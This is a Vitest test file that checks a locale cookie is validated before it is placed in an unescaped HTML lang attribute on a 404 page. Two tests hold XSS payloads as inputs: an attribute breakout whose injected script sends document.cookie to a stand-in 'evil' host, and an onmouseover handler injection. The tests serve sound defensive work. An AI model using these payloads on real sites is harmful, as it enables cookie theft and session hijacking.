import { describe, expect, it } from 'vitest';
import { toLocale } from '#paraglide/runtime.js';
import { DEFAULT_LANGUAGE } from '#lib/utils/constants.js';

// Guards the hooks.server.ts unmatched-route bail-out, which interpolates the
// CISO_LOCALE cookie into the unescaped `<html lang="%lang%">` attribute.
const resolveLocale = (cookie: string | undefined) => toLocale(cookie) ?? DEFAULT_LANGUAGE;

describe('CISO_LOCALE cookie resolution for the 404 shell', () => {
	it('accepts a known locale', () => {
		expect(resolveLocale('fr')).toBe('fr');
	});

	it('canonicalises case, matching paraglide', () => {
		expect(resolveLocale('EN')).toBe('en');
	});

	it('falls back when the cookie is absent', () => {
		expect(resolveLocale(undefined)).toBe(DEFAULT_LANGUAGE);
	});

	it('rejects an attribute-breakout payload', () => {
		const payload = 'en"><script>fetch("//evil/?c="+document.cookie)</script><x a="';
		expect(resolveLocale(payload)).toBe(DEFAULT_LANGUAGE);
	});

	it('rejects an event-handler breakout payload', () => {
		expect(resolveLocale('en" onmouseover="alert(1)')).toBe(DEFAULT_LANGUAGE);
	});
});
